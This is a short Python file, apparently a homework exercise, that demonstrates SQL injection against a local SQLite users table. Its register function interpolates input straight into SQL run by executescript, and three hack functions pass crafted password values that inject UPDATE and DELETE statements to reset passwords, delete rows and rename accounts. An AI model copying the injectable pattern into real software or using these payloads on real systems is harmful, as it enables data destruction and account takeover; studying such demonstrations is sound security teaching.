import sqlite3


def register(username: str, password: str) -> None:
    with sqlite3.connect('../homework.db') as conn:
        cursor = conn.cursor()
        print(f"""
            INSERT INTO `table_users` (username, password)
            VALUES ('{username}', '{password}')  
            """)
        cursor.executescript(
            f"""
            INSERT INTO `table_users` (username, password)
            VALUES ('{username}', '{password}')  
            """
        )
        conn.commit()


def hack() -> None:
    username: str = """hi"""
    password: str = """from_me');
    UPDATE 'table_users'
        SET password = 123
        WHERE username LIKE 'А%';
    --"""
    register(username, password)

def hack2() -> None:
    username: str = """hi"""
    password: str = """from_me');
    DELETE
        FROM 'table_users'
        WHERE username LIKE 'Б%';
    --"""
    register(username, password)

def hack3() -> None:
    username: str = """hi"""
    password: str = """from_me');
    UPDATE 'table_users'
        SET username = 'hacked{}'
        WHERE username = (
            SELECT username
            FROM 'table_users'
            WHERE username LIKE 'Л%'
            LIMIT 1
        );
    UPDATE 'table_users'
        SET password = 123
        WHERE username LIKE 'hacked%'
    --"""
    for i in range(10):

        register(username, password.format(i))


if __name__ == '__main__':
    register('wignorbo', 'sjkadnkjasdnui31jkdwq')
    hack()
    print('hack1 ok')
    hack2()
    print('hack2 ok')
    hack3()
    print('hack3 ok')
